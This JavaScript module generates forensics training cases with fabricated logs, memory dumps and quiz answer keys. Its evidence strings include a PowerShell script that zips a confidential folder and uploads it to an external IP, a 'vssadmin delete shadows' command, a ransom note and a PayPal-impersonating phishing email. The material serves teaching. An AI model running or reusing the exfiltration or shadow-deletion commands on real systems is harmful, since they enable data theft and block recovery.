// Digital Forensics Case Generator
// Generates realistic forensic investigation scenarios

const caseTemplates = [
  {
    id: 'breach_001',
    title: '🔍 The Midnight Breach',
    description: 'A company server was compromised at 2:47 AM. Analyze the evidence to determine how the attacker gained access.',
    scenario: 'Security logs show unusual activity on the web server. Multiple failed login attempts were followed by a successful authentication. Investigate the evidence to piece together the attack.',
    difficulty: 'medium',
    category: 'intrusion',
    evidenceTypes: ['log', 'file', 'network', 'log']
  },
  {
    id: 'insider_002',
    title: '🕵️ The Insider Threat',
    description: 'Confidential documents were leaked to competitors. Investigate employee activity to identify the culprit.',
    scenario: 'HR reports that sensitive product designs appeared on a competitor\'s website. File access logs and email records need analysis.',
    difficulty: 'hard',
    category: 'insider',
    evidenceTypes: ['log', 'file', 'memory', 'network']
  },
  {
    id: 'ransomware_003',
    title: '💀 Ransomware Attack',
    description: 'Files across the network were encrypted. Trace the infection vector and identify the ransomware variant.',
    scenario: 'Users reported encrypted files with .locked extensions. System logs show suspicious process execution.',
    difficulty: 'hard',
    category: 'malware',
    evidenceTypes: ['file', 'memory', 'log', 'network']
  },
  {
    id: 'phishing_004',
    title: '🎣 Phishing Campaign',
    description: 'Multiple employees clicked a malicious link. Analyze email headers and network traffic.',
    scenario: 'IT detected unusual outbound connections after employees received a fake invoice email.',
    difficulty: 'easy',
    category: 'phishing',
    evidenceTypes: ['file', 'network', 'log', 'memory']
  },
  {
    id: 'data_exfil_005',
    title: '📤 Data Exfiltration',
    description: 'Large amounts of data were transferred to an external server. Identify what was stolen.',
    scenario: 'Network monitoring detected 50GB of data sent to an unknown IP address over encrypted channels.',
    difficulty: 'medium',
    category: 'exfiltration',
    evidenceTypes: ['network', 'log', 'file', 'memory']
  }
];

const evidenceGenerators = {
  log: (caseType, timestamp) => {
    const logs = {
      intrusion: {
        name: 'access.log',
        content: `192.168.1.100 - - [${timestamp}:02:45:12] "POST /login HTTP/1.1" 401
192.168.1.100 - - [${timestamp}:02:45:15] "POST /login HTTP/1.1" 401
192.168.1.100 - - [${timestamp}:02:45:18] "POST /login HTTP/1.1" 401
192.168.1.100 - - [${timestamp}:02:47:23] "POST /login HTTP/1.1" 200
192.168.1.100 - admin [${timestamp}:02:47:45] "GET /admin/users HTTP/1.1" 200
192.168.1.100 - admin [${timestamp}:02:48:12] "POST /admin/users/export HTTP/1.1" 200`,
        description: 'Web server access logs showing authentication attempts',
        suspicious: true
      },
      insider: {
        name: 'file_access.log',
        content: `[${timestamp} 14:23:15] USER: jsmith - ACCESS: /confidential/product_specs.pdf - READ
[${timestamp} 14:23:45] USER: jsmith - ACCESS: /confidential/product_specs.pdf - COPY
[${timestamp} 14:24:10] USER: jsmith - USB DEVICE CONNECTED: Kingston 32GB
[${timestamp} 14:25:30] USER: jsmith - FILE TRANSFER: product_specs.pdf -> E:\\
[${timestamp} 14:26:00] USER: jsmith - USB DEVICE DISCONNECTED`,
        description: 'File access audit logs',
        suspicious: true
      },
      malware: {
        name: 'system.log',
        content: `[${timestamp} 09:15:23] INFO: User opened email attachment: invoice_2024.pdf.exe
[${timestamp} 09:15:25] WARNING: Unsigned executable launched: C:\\Temp\\invoice_2024.pdf.exe
[${timestamp} 09:15:27] CRITICAL: Process spawned: cmd.exe /c vssadmin delete shadows /all /quiet
[${timestamp} 09:15:30] CRITICAL: Mass file encryption detected in C:\\Users\\Documents
[${timestamp} 09:15:45] ALERT: Ransom note created: README_DECRYPT.txt`,
        description: 'System event logs',
        suspicious: true
      },
      phishing: {
        name: 'email_server.log',
        content: `[${timestamp} 10:30:15] RECEIVED: from mail.suspicious-domain.com [45.67.89.123]
[${timestamp} 10:30:16] SUBJECT: "Urgent: Invoice Payment Required"
[${timestamp} 10:30:17] ATTACHMENT: invoice_Q4.pdf.exe (2.3 MB)
[${timestamp} 10:32:45] USER: mjones CLICKED LINK: http://45.67.89.123/login
[${timestamp} 10:32:50] WARNING: Credentials submitted to external domain`,
        description: 'Email server logs',
        suspicious: true
      },
      exfiltration: {
        name: 'firewall.log',
        content: `[${timestamp} 03:15:00] ALLOW: 10.0.0.50:443 -> 185.220.101.45:443 (HTTPS)
[${timestamp} 03:15:05] DATA TRANSFER: 10.0.0.50 -> 185.220.101.45 (5.2 GB)
[${timestamp} 03:20:10] DATA TRANSFER: 10.0.0.50 -> 185.220.101.45 (8.7 GB)
[${timestamp} 03:25:15] DATA TRANSFER: 10.0.0.50 -> 185.220.101.45 (12.3 GB)
[${timestamp} 03:30:20] CONNECTION CLOSED: 10.0.0.50 -> 185.220.101.45`,
        description: 'Firewall logs showing outbound traffic',
        suspicious: true
      }
    };
    return logs[caseType] || logs.intrusion;
  },

  file: (caseType, timestamp) => {
    const files = {
      intrusion: {
        name: 'passwords.txt',
        content: `admin:password123
admin:admin123
admin:P@ssw0rd!
admin:Admin2024
admin:Welcome123`,
        description: 'Suspicious file found in /tmp directory',
        suspicious: true
      },
      insider: {
        name: 'email_draft.txt',
        content: `To: competitor@rival-corp.com
Subject: Confidential Information

Hi,

As discussed, I'm attaching the product specifications you requested.
The payment should be transferred to account #4532-8901-2345.

Best regards`,
        description: 'Deleted email draft recovered from disk',
        suspicious: true
      },
      malware: {
        name: 'README_DECRYPT.txt',
        content: `🔒 YOUR FILES HAVE BEEN ENCRYPTED 🔒

All your important files have been encrypted with military-grade encryption.

To decrypt your files, you must pay 0.5 BTC to:
bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh

After payment, contact: decrypt@darkweb.onion

You have 72 hours before the decryption key is destroyed.`,
        description: 'Ransom note found on infected systems',
        suspicious: true
      },
      phishing: {
        name: 'malicious_email.eml',
        content: `From: billing@paypa1-secure.com
To: employees@company.com
Subject: Urgent: Invoice Payment Required

Dear Customer,

Your account has been suspended due to unpaid invoice #INV-2024-9876.

Click here to verify your payment: http://paypa1-secure.com/verify

Failure to respond within 24 hours will result in account termination.

PayPal Security Team`,
        description: 'Phishing email with spoofed sender',
        suspicious: true
      },
      exfiltration: {
        name: 'exfil_script.ps1',
        content: `# Data Exfiltration Script
$target = "185.220.101.45"
$files = Get-ChildItem -Path "C:\\Confidential" -Recurse
$archive = "C:\\Temp\\backup.zip"

Compress-Archive -Path $files -DestinationPath $archive
Invoke-WebRequest -Uri "https://$target/upload" -Method POST -InFile $archive`,
        description: 'PowerShell script found in temp directory',
        suspicious: true
      }
    };
    return files[caseType] || files.intrusion;
  },

  network: (caseType, timestamp) => {
    const captures = {
      intrusion: {
        name: 'network_capture.pcap',
        content: `Source: 192.168.1.100
Destination: 10.0.0.50:443
Protocol: HTTPS
Payload: Encrypted user data export (2.3 MB)
Timestamp: ${timestamp} 02:48:15`,
        description: 'Network traffic capture showing data exfiltration',
        suspicious: true
      },
      insider: {
        name: 'dns_queries.log',
        content: `${timestamp} 14:20:00 jsmith-laptop -> wetransfer.com
${timestamp} 14:20:15 jsmith-laptop -> mega.nz
${timestamp} 14:23:30 jsmith-laptop -> anonfiles.com
${timestamp} 14:24:45 jsmith-laptop -> competitor-corp.com`,
        description: 'DNS query logs from employee workstation',
        suspicious: true
      },
      malware: {
        name: 'c2_traffic.pcap',
        content: `Source: 10.0.0.75:49152
Destination: 45.67.89.123:8080
Protocol: HTTP
User-Agent: Mozilla/5.0 (Ransomware/1.0)
Payload: {"status":"encrypted","files":1247,"btc":"bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh"}`,
        description: 'Command & Control communication',
        suspicious: true
      },
      phishing: {
        name: 'http_traffic.pcap',
        content: `POST /login HTTP/1.1
Host: paypa1-secure.com
Content-Type: application/x-www-form-urlencoded

username=mjones@company.com&password=SecurePass123&cc=4532-8901-2345-6789`,
        description: 'HTTP traffic showing credential theft',
        suspicious: true
      },
      exfiltration: {
        name: 'ssl_decrypt.log',
        content: `Connection: 10.0.0.50:443 -> 185.220.101.45:443
TLS Version: 1.3
Cipher: TLS_AES_256_GCM_SHA384
Data Transferred: 50.2 GB
Files: customer_database.sql, financial_records.xlsx, employee_data.csv
Duration: 45 minutes`,
        description: 'Decrypted SSL session showing file transfers',
        suspicious: true
      }
    };
    return captures[caseType] || captures.intrusion;
  },

  memory: (caseType, timestamp) => {
    const dumps = {
      intrusion: {
        name: 'memory_dump.dmp',
        content: `Process: chrome.exe (PID: 4532)
Command Line: "C:\\Program Files\\Google\\Chrome\\chrome.exe" --password-store=basic
Loaded Modules: kernel32.dll, ntdll.dll, user32.dll
Suspicious Strings:
  - admin:P@ssw0rd!
  - 192.168.1.100
  - /admin/users/export`,
        description: 'Memory dump from browser process',
        suspicious: false
      },
      insider: {
        name: 'process_memory.dmp',
        content: `Process: outlook.exe (PID: 2341)
Clipboard Contents: "competitor@rival-corp.com"
Recent Files: product_specs.pdf, financial_data.xlsx
USB History: Kingston 32GB (Serial: 0019E06B9C9BF9A0F7550C20)`,
        description: 'Memory analysis of email client',
        suspicious: true
      },
      malware: {
        name: 'malware_memory.dmp',
        content: `Process: invoice_2024.pdf.exe (PID: 7823)
Parent Process: explorer.exe
Injected Code: Yes (Process Hollowing detected)
Encryption Key: AES-256 (0x4A7F2E9B...)
C2 Server: 45.67.89.123:8080
Mutex: Global\\RansomLock2024`,
        description: 'Memory dump of malicious process',
        suspicious: true
      },
      phishing: {
        name: 'browser_memory.dmp',
        content: `Process: firefox.exe (PID: 5621)
Form Data Captured:
  - username: mjones@company.com
  - password: SecurePass123
  - credit_card: 4532-8901-2345-6789
Visited URLs:
  - http://paypa1-secure.com/login
  - http://45.67.89.123/harvest`,
        description: 'Browser memory showing credential theft',
        suspicious: true
      },
      exfiltration: {
        name: 'powershell_memory.dmp',
        content: `Process: powershell.exe (PID: 3456)
Command History:
  - Get-ChildItem -Path "C:\\Confidential" -Recurse
  - Compress-Archive -Path $files -DestinationPath backup.zip
  - Invoke-WebRequest -Uri "https://185.220.101.45/upload"
Variables:
  - $target = "185.220.101.45"
  - $archive = "C:\\Temp\\backup.zip"`,
        description: 'PowerShell process memory',
        suspicious: true
      }
    };
    return dumps[caseType] || dumps.intrusion;
  }
};

const questionGenerators = {
  intrusion: [
    {
      question: 'What type of attack was used to gain initial access?',
      options: [
        'SQL Injection',
        'Brute Force / Password Spraying',
        'Cross-Site Scripting (XSS)',
        'Man-in-the-Middle Attack'
      ],
      correctAnswer: 1,
      explanation: 'The access logs show multiple failed login attempts followed by a successful one, and a passwords.txt file was found, indicating a brute force or password spraying attack.'
    },
    {
      question: 'What was the attacker\'s IP address?',
      options: [
        '10.0.0.50',
        '192.168.1.1',
        '192.168.1.100',
        '172.16.0.1'
      ],
      correctAnswer: 2,
      explanation: 'The IP address 192.168.1.100 appears in all suspicious activities in the access logs.'
    },
    {
      question: 'What did the attacker do after gaining access?',
      options: [
        'Deleted system files',
        'Installed ransomware',
        'Exported user data',
        'Created new admin accounts'
      ],
      correctAnswer: 2,
      explanation: 'The logs show the attacker accessed /admin/users/export and network capture shows 2.3 MB of encrypted data being sent out.'
    }
  ],
  insider: [
    {
      question: 'What method did the insider use to exfiltrate data?',
      options: [
        'Email attachment',
        'USB drive',
        'Cloud storage',
        'Network share'
      ],
      correctAnswer: 1,
      explanation: 'File access logs show a USB device was connected and files were transferred to the E:\\ drive (USB).'
    },
    {
      question: 'Which employee is the primary suspect?',
      options: [
        'mjones',
        'jsmith',
        'admin',
        'root'
      ],
      correctAnswer: 1,
      explanation: 'User "jsmith" appears in all suspicious file access logs and USB connection events.'
    },
    {
      question: 'What evidence suggests premeditation?',
      options: [
        'Deleted browser history',
        'Draft email to competitor',
        'VPN usage',
        'Encrypted files'
      ],
      correctAnswer: 1,
      explanation: 'A deleted email draft addressed to a competitor with mention of payment for confidential information was recovered.'
    }
  ],
  malware: [
    {
      question: 'What type of malware infected the system?',
      options: [
        'Trojan',
        'Worm',
        'Ransomware',
        'Rootkit'
      ],
      correctAnswer: 2,
      explanation: 'The ransom note, file encryption, and shadow copy deletion are characteristic of ransomware.'
    },
    {
      question: 'How did the malware initially infect the system?',
      options: [
        'Drive-by download',
        'Email attachment',
        'USB device',
        'Network exploit'
      ],
      correctAnswer: 1,
      explanation: 'System logs show a user opened "invoice_2024.pdf.exe" from an email attachment.'
    },
    {
      question: 'What technique did the malware use to avoid recovery?',
      options: [
        'Disabled antivirus',
        'Deleted shadow copies',
        'Corrupted backups',
        'Encrypted MBR'
      ],
      correctAnswer: 1,
      explanation: 'The logs show the command "vssadmin delete shadows /all /quiet" was executed to delete Volume Shadow Copies.'
    }
  ],
  phishing: [
    {
      question: 'What social engineering technique was used?',
      options: [
        'Pretexting',
        'Urgency/Fear',
        'Authority',
        'Scarcity'
      ],
      correctAnswer: 1,
      explanation: 'The email uses urgency ("Urgent", "24 hours") and fear (account suspension) to pressure victims.'
    },
    {
      question: 'What is the primary indicator this email is malicious?',
      options: [
        'Poor grammar',
        'Spoofed domain (paypa1 vs paypal)',
        'No company logo',
        'Generic greeting'
      ],
      correctAnswer: 1,
      explanation: 'The domain "paypa1-secure.com" uses the number "1" instead of the letter "l" to impersonate PayPal.'
    },
    {
      question: 'What information was compromised?',
      options: [
        'Email addresses only',
        'Usernames and passwords',
        'Credit card numbers',
        'All of the above'
      ],
      correctAnswer: 3,
      explanation: 'HTTP traffic shows username, password, and credit card information were submitted to the malicious site.'
    }
  ],
  exfiltration: [
    {
      question: 'How much data was exfiltrated?',
      options: [
        '5.2 GB',
        '26.2 GB',
        '50.2 GB',
        '100 GB'
      ],
      correctAnswer: 2,
      explanation: 'The SSL decrypt log shows a total of 50.2 GB was transferred over the encrypted connection.'
    },
    {
      question: 'What method was used to exfiltrate the data?',
      options: [
        'FTP transfer',
        'Email attachments',
        'HTTPS upload',
        'DNS tunneling'
      ],
      correctAnswer: 2,
      explanation: 'The PowerShell script and network logs show data was uploaded via HTTPS to an external server.'
    },
    {
      question: 'What type of data was stolen?',
      options: [
        'System logs only',
        'Customer and financial data',
        'Application binaries',
        'Email archives'
      ],
      correctAnswer: 1,
      explanation: 'The SSL session log lists customer_database.sql, financial_records.xlsx, and employee_data.csv as transferred files.'
    }
  ]
};

export function generateForensicsCase(difficulty = 'medium') {
  // Filter templates by difficulty
  const templates = caseTemplates.filter(t => 
    difficulty === 'any' || t.difficulty === difficulty
  );
  
  const template = templates[Math.floor(Math.random() * templates.length)];
  const timestamp = new Date().toISOString().split('T')[0];
  
  // Generate evidence based on template
  const evidence = template.evidenceTypes.map((type, idx) => {
    const evidenceData = evidenceGenerators[type](template.category, timestamp);
    return {
      id: `ev${idx + 1}`,
      type,
      ...evidenceData,
      timestamp: `${timestamp} ${String(Math.floor(Math.random() * 24)).padStart(2, '0')}:${String(Math.floor(Math.random() * 60)).padStart(2, '0')}:${String(Math.floor(Math.random() * 60)).padStart(2, '0')}`
    };
  });

  // Get questions for this case type
  const questions = questionGenerators[template.category] || questionGenerators.intrusion;

  return {
    ...template,
    evidence,
    questions,
    timeLimit: difficulty === 'easy' ? 600 : difficulty === 'medium' ? 300 : 180
  };
}

export function getForensicsCaseById(caseId) {
  const template = caseTemplates.find(t => t.id === caseId);
  if (!template) return null;
  
  return generateForensicsCase(template.difficulty);
}

export function listForensicsCases() {
  return caseTemplates.map(t => ({
    id: t.id,
    title: t.title,
    description: t.description,
    difficulty: t.difficulty,
    category: t.category
  }));
}
